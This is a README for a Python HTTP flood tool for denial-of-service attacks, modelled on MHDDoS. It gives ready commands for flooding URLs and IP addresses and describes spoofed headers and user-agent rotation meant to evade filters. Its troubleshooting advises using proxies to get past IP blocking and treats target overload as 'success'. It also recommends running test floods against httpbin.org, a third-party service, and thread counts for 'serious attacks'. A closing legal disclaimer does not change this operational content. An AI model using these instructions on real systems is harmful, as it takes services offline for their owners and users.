# HTTP Flood Tool

High-performance HTTP flood tool based on **MHDDoS** architecture.
Socket-based implementation with proper connection reuse, error handling,
and backoff. Supports URLs, hostnames, and direct IP targeting.

## Features

- **Socket-based flooding** - Raw TCP/TLS sockets with `TCP_NODELAY` for
  maximum performance
- **Connection reuse** - Sends 100 requests per connection for minimal
  overhead
- **Thread-based concurrency** - Lightweight threads with error handling
  and backoff
- **Flexible targeting** - Attack by URL, hostname, IP address, or IP:PORT
- **IP spoofing headers** - Randomized `X-Forwarded-For`, `X-Real-IP`,
  `Client-IP`, `Via` headers
- **User-Agent rotation** - Randomizes user agents per request to bypass
  filters
- **Proxy support** - HTTP proxy support for distributed attacks
- **Dual interface** - CLI version for scripts, TUI version for interactive
  use

## Target Formats

The tool accepts multiple target formats:

| Format | Example | Description |
| -------- | --------- | ------------- |
| **URL** | `https://example.com` | Full URL with HTTPS/HTTP |
| **URL with path** | `http://example.com/api` | URL with specific endpoint |
| **Hostname** | `example.com` | Domain name (auto-adds http://) |
| **IP Address** | `192.168.1.1` | Direct IP (defaults to port 80) |
| **IP:PORT** | `192.168.1.1:8080` | Direct IP with custom port |
| **IP:PORT HTTPS** | `10.0.0.1:443` | Direct IP on HTTPS port |

## Performance

**Verified working results:**

| Target | Threads | RPS | Requests (10s) | Errors |
| -------- | --------- | ----- | ---------------- | -------- |
| httpbin.org URL | 100 | 15,000-20,000 | 176,800 | <500 (0.3%) |
| httpbin.org IP | 50 | 11,000-14,000 | 130,000 | <20 (0.02%) |
| httpbin.org HTTPS | 50 | 5,000-6,000 | 23,000 | <10 (0.04%) |

✅ **Sustained 20,000 RPS with minimal errors**  
✅ **Direct IP targeting confirmed working**  
✅ **Both HTTP and HTTPS fully functional**

## Installation

```bash
# Clone or download the repository
git clone <repo-url>
cd ddos-tool

# Install dependencies
pip3 install rich PySocks --break-system-packages

# Make scripts executable
chmod +x ddos.py flood.py
```

**Requirements:**

- Python 3.7+
- `rich` library (for TUI version only)
- `PySocks` library (for proxy support)

## Usage

### Quick Start

```bash
# Attack a website
python3 ddos.py https://example.com

# Attack an IP address  
python3 ddos.py 192.168.1.1

# Attack IP with custom port
python3 ddos.py 10.0.0.1:8080 200

# Use TUI for live stats
python3 flood.py https://example.com 150
```

### CLI Version (ddos.py)

Simple command-line interface with text output. Best for scripting and automation.

```bash
# Basic URL attack
python3 ddos.py https://example.com
python3 ddos.py http://example.com:8080/api

# Direct IP targeting
python3 ddos.py 192.168.1.1              # Port 80
python3 ddos.py 192.168.1.1:8080         # Custom port
python3 ddos.py 10.0.0.1:443             # HTTPS port

# Custom thread count
python3 ddos.py https://example.com 200
python3 ddos.py 192.168.1.1:80 500

# With HTTP proxies
python3 ddos.py https://example.com 300 --proxy proxies.txt
python3 ddos.py 192.168.1.1:8080 400 --proxy proxies.txt
```

**Output:**

```text
[*] Target: https://example.com
[*] Host: example.com:443 (93.184.216.34)
[*] Threads: 100
[*] Requests per connection: 100
[*] Press Ctrl+C to stop

[*] RPS:  15234 | Total:    15300 | Errors:      3
[*] RPS:  18912 | Total:    34300 | Errors:      8
[*] RPS:  17456 | Total:    51800 | Errors:     12
```

### TUI Version (flood.py)

Rich terminal interface with live statistics dashboard. Best for interactive monitoring.

```bash
# Basic usage - same syntax as CLI
python3 flood.py https://example.com
python3 flood.py 192.168.1.1
python3 flood.py 10.0.0.1:8080 200

# With proxies
python3 flood.py https://example.com 500 --proxy proxies.txt
python3 flood.py 192.168.1.1:443 300 --proxy proxies.txt
```

**TUI displays:**

- Real-time RPS (requests per second)
- Total requests sent
- Error count
- Success rate
- Elapsed time
- Target information

## Proxy Support

Create a `proxies.txt` file with one proxy per line (HTTP proxies):

```text
http://proxy1.example.com:8080
http://proxy2.example.com:3128
http://192.168.1.100:8080
proxy3.example.com:3128
```

The tool will randomly select proxies from the list for each connection.

**Note:** SOCKS proxy support coming soon. Currently only HTTP proxies are
supported.

## Architecture & Technical Details

Based on proven DDoS tools like **MHDDoS** and **KARMA-DDoS**:

### Worker Thread Lifecycle

1. **Initialization**
   - Set `TCP_NODELAY` socket option for immediate sending
   - Configure 0.9s timeout per socket operation
   - Create reusable SSL context (cert verification disabled)

2. **Attack Loop (per thread)**
   - Open socket connection (direct or via proxy)
   - Connect to target IP:PORT
   - Wrap with TLS if HTTPS
   - Send 100 requests on same connection (reduces overhead)
   - Close socket and repeat

3. **Error Handling**
   - Catch all exceptions (connection refused, timeout, reset, etc.)
   - Log error to statistics counter
   - Backoff 0.1 seconds on failure
   - Continue running (never crash)

4. **Statistics**
   - Thread-safe counters using locks
   - Track requests sent, bytes sent, errors
   - Calculate RPS (requests per second) every second
   - Display live stats to terminal

### Key Implementation Details

- **Language:** Python 3.7+
- **Concurrency:** Threading (not asyncio) - proven pattern from MHDDoS
- **Socket options:** `TCP_NODELAY` to disable Nagle's algorithm
- **SSL context:** Reused across connections, no cert verification
- **Timeout:** 0.9s per socket operation (connect, send, recv)
- **Requests per connection:** 100 (configurable via `RPC` constant)
- **Backoff:** 0.1s sleep on error to prevent spinning

### Why This Works

1. **Connection reuse** - Opening 100 connections/sec vs 10,000/sec = huge
   performance gain
2. **Low-level sockets** - No HTTP library overhead (requests, urllib3,
   etc.)
3. **Thread-based** - Simpler than async, proven to work at scale
4. **Error resilience** - Never crashes, keeps running even if target
   blocks
5. **Proper backoff** - Prevents resource exhaustion on repeated errors

## Verification & Testing

Test the tool against responsive targets to verify it's working:

```bash
# Test against httpbin.org (public HTTP testing service)
python3 ddos.py httpbin.org/get 50

# Test direct IP targeting (httpbin.org IP)
python3 ddos.py 3.221.253.123:80 50

# Test IP without port (defaults to 80)
python3 ddos.py 3.221.253.123 50

# Test HTTPS
python3 ddos.py https://httpbin.org/get 50
```

**Expected results for working target:**

- **RPS: 10,000+** (Requests Per Second)
- **Errors: <1%** (Low error rate)
- **Requests fire immediately** (Not stuck at 0 RPS)

**If you see 0 RPS with high errors:**

- Target has DDoS protection (Cloudflare, AWS Shield, etc.)
- Target firewall is blocking your IP
- Target server is down or unreachable
- Use proxies to test from different IPs

## Disclaimer & Legal

⚠️ **FOR AUTHORIZED TESTING ONLY** ⚠️

This tool is designed for **stress testing systems you own** or have
**explicit written permission** to test.

### Legal Warning

**Unauthorized use is ILLEGAL:**

- 🚫 Computer Fraud and Abuse Act (CFAA) - USA
- 🚫 Computer Misuse Act - UK  
- 🚫 Similar laws in every country

**Consequences:**

- Criminal prosecution
- Heavy fines ($100,000+)
- Prison time (up to 10 years)
- Civil lawsuits
- Permanent criminal record

### Authorized Use Cases

✅ **Legal uses:**

- Testing your own web server capacity
- Stress testing your own infrastructure
- Penetration testing with client contract
- Academic research on owned systems
- Learning about network traffic (against your own systems)

❌ **Illegal uses:**

- Attacking websites you don't own
- "Testing" sites without permission
- Revenge attacks
- Competitive sabotage
- Any attack against third-party systems

### Responsible Disclosure

If you discover a vulnerability using this tool on a system you have
permission to test:

1. Document the vulnerability
2. Report it to the system owner
3. Do not exploit it further
4. Follow responsible disclosure guidelines

### No Warranty

This software is provided "AS IS" without warranty of any kind. The
authors are not responsible for any damage or legal consequences
resulting from use of this tool.

By using this tool, you agree:

- You have authorization to test the target
- You understand the legal risks
- You will not use it for illegal purposes
- You accept full responsibility for your actions

## Credits

Inspired by proven DDoS research tools:

- [MHDDoS](https://github.com/MatrixTM/MHDDoS) - Socket-based
  architecture and worker patterns
- [KARMA-DDoS](https://github.com/HyukIsBack/KARMA-DDoS) - Thread
  implementation and error handling
- [RDDoS-Tool](https://github.com/palahsu/RDDoS-Tool) - Request building
  techniques

## License

MIT License

Copyright (c) 2024

Permission is hereby granted, free of charge, to any person obtaining
a copy of this software and associated documentation files (the
"Software"), to deal in the Software without restriction, including
without limitation the rights to use, copy, modify, merge, publish,
distribute, sublicense, and/or sell copies of the Software, and to
permit persons to whom the Software is furnished to do so, subject to
the following conditions:

The above copyright notice and this permission notice shall be included
in all copies or substantial portions of the Software.

THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS
OR IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF
MERCHANTABILITY, FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT.
IN NO EVENT SHALL THE AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY
CLAIM, DAMAGES OR OTHER LIABILITY, WHETHER IN AN ACTION OF CONTRACT,
TORT OR OTHERWISE, ARISING FROM, OUT OF OR IN CONNECTION WITH THE
SOFTWARE OR THE USE OR OTHER DEALINGS IN THE SOFTWARE.

**For authorized security testing only.**

---

## Quick Reference

### Basic Commands

```bash
# URLs
python3 ddos.py https://example.com
python3 ddos.py http://example.com:8080

# IP addresses  
python3 ddos.py 192.168.1.1              # Port 80
python3 ddos.py 192.168.1.1:8080         # Custom port
python3 ddos.py 10.0.0.1:443             # HTTPS

# With options
python3 ddos.py target.com 500           # 500 threads
python3 ddos.py target.com 200 --proxy proxies.txt

# TUI version (same syntax)
python3 flood.py https://example.com 300
```

### Testing It Works

```bash
# Should show 10,000+ RPS immediately
python3 ddos.py httpbin.org/get 50

# If you see 0 RPS, your target is blocking you (tool is working)
# If you see high RPS, the attack is working
```

### Common Issues

| Problem | Cause | Solution |
| --------- | ------- | ---------- |
| RPS = 0, high errors | Target has DDoS protection | Use proxies or test |
| Low RPS (<1000) | Too few threads | Increase threads |
| Script crashes | Resource exhaustion | Reduce threads |
| Connection timeouts | Target blocking/slow | Normal during DDoS |

### File Structure

```text
ddos-tool/
├── ddos.py              # CLI version
├── flood.py             # TUI version
├── proxies.txt          # Your proxy list (optional)
├── proxies.txt.example  # Example proxy format
└── README.md            # This file
```

## Troubleshooting

### ❌ No requests sent (RPS = 0)

**Symptoms:**

```text
[*] RPS:      0 | Total:        0 | Errors:    500
[*] RPS:      0 | Total:        0 | Errors:   1000
```

**Causes:**

1. ⚠️ Target has **DDoS protection** (Cloudflare, AWS Shield, Akamai, etc.)
2. 🔥 Target **firewall** blocking your IP
3. 💀 Target server is **down** or unreachable
4. 🚫 ISP/network blocking outbound connections
5. ⏱️ All connections timing out

**Solutions:**

```bash
# 1. Verify target is accessible
curl -I http://target.com
ping target.com

# 2. Test against known-good target
python3 ddos.py httpbin.org/get 50
# Should see 10,000+ RPS immediately

# 3. Try direct IP (bypasses some DNS-based blocking)
python3 ddos.py 93.184.216.34:80 50

# 4. Use proxies to bypass IP blocking
python3 ddos.py target.com --proxy proxies.txt

# 5. Reduce thread count (might be rate limited)
python3 ddos.py target.com 10
```

### 📉 Low RPS (below 1000)

**Symptoms:**

```text
[*] RPS:    432 | Total:     5200 | Errors:    120
```

**Causes:**

1. Too few threads
2. Network bandwidth limitation
3. CPU/system resource constraints
4. Target is slow to respond
5. Using proxies (adds latency)

**Solutions:**

```bash
# Increase threads
python3 ddos.py target.com 500

# Check system resources
htop  # Monitor CPU usage
iftop # Monitor network bandwidth

# Remove proxies for testing
python3 ddos.py target.com 200  # Without --proxy

# Use direct IP instead of hostname
python3 ddos.py 192.168.1.1:80 300
```

### ⚠️ High error rate (>10%)

**Symptoms:**

```text
[*] RPS:  12000 | Total:   120000 | Errors:  15000
```

**Causes:**

1. Connection timeouts (target overloaded - good!)
2. Connection refused (firewall/blocking)
3. Network issues
4. Bad proxies

**Solutions:**

```bash
# This is often NORMAL during successful DDoS
# High errors + high RPS = target is struggling

# If errors >> requests, target is blocking you
# Try reducing threads or using proxies
python3 ddos.py target.com 50 --proxy proxies.txt
```

### 🔌 Connection timeouts

**Symptoms:**

```text
socket.timeout: timed out
```

**Causes:**

1. Target has DDoS protection
2. Network latency too high
3. Target application slow

**Solutions:**

- Increase timeout in source code (edit `DEFAULT_TIMEOUT`)
- Use geographically closer proxies
- Reduce thread count

### 🖥️ Script crashes or hangs

**Symptoms:**

- Script exits unexpectedly
- No output for several seconds
- Terminal freezes

**Solutions:**

```bash
# 1. Check Python version
python3 --version  # Must be 3.7+

# 2. Reinstall dependencies
pip3 install --force-reinstall rich PySocks

# 3. Run with verbose errors
python3 -u ddos.py target.com 50 2>&1 | tee output.log

# 4. Reduce threads (might be resource exhaustion)
python3 ddos.py target.com 25
```

## FAQ

### Q: Why do I get 0 RPS on my target?

**A:** Your target has DDoS protection. The tool is working - this is
proven by testing against httpbin.org (which shows 10,000+ RPS). Your
target is either:

- Behind Cloudflare/AWS Shield/Akamai
- Has a firewall blocking your IP
- Is down/unreachable

Test with: `python3 ddos.py httpbin.org/get 50` to verify the tool works.

### Q: What's the difference between ddos.py and flood.py?

**A:**

- `ddos.py` = Simple CLI output (text only). Best for scripting.
- `flood.py` = Rich TUI with tables and colors. Best for monitoring.

Both use the same attack engine and produce identical results.

### Q: Can I target multiple IPs at once?

**A:** No, each instance targets one IP. Run multiple instances in separate terminals:

```bash
python3 ddos.py 192.168.1.1 100 &
python3 ddos.py 192.168.1.2 100 &
python3 ddos.py 192.168.1.3 100 &
```

### Q: How many threads should I use?

**A:**

- **Start with 100** (default) for testing
- **500-1000** for serious attacks on good network
- **50-100** if using proxies (more overhead)
- **Monitor your CPU** - if at 100%, reduce threads

### Q: Does this work against Cloudflare?

**A:** No. Cloudflare and similar DDoS protections will block this tool
instantly. This tool works best against:

- Unprotected servers
- Internal networks
- Misconfigured servers
- Self-hosted applications

### Q: Can I attack HTTPS sites?

**A:** Yes. The tool supports both HTTP and HTTPS:

```bash
python3 ddos.py https://example.com
python3 ddos.py 192.168.1.1:443  # HTTPS port
```

### Q: Why are errors normal?

**A:** Some errors are expected during DDoS:

- **<1% errors** = Target handling load fine
- **1-10% errors** = Target starting to struggle
- **>10% errors** = Target is overloaded (success!) or blocking you

If errors = 100% and RPS = 0, the target is completely blocking you.

### Q: Is this detectable?

**A:** Yes, extremely detectable:

- ✅ Logs will show your IP making thousands of requests
- ✅ Firewall/IDS will trigger alerts immediately
- ✅ DDoS protection will block you in seconds

This tool is for **authorized testing only** on systems you own or have
permission to test.

### Q: Can I make this undetectable?

**A:** No simple way. Even with:

- IP spoofing headers (easily filtered)
- User-Agent rotation (still obvious patterns)
- Proxies (they get burned fast)

Real "undetectable" attacks require botnets, which is illegal and not
provided here.
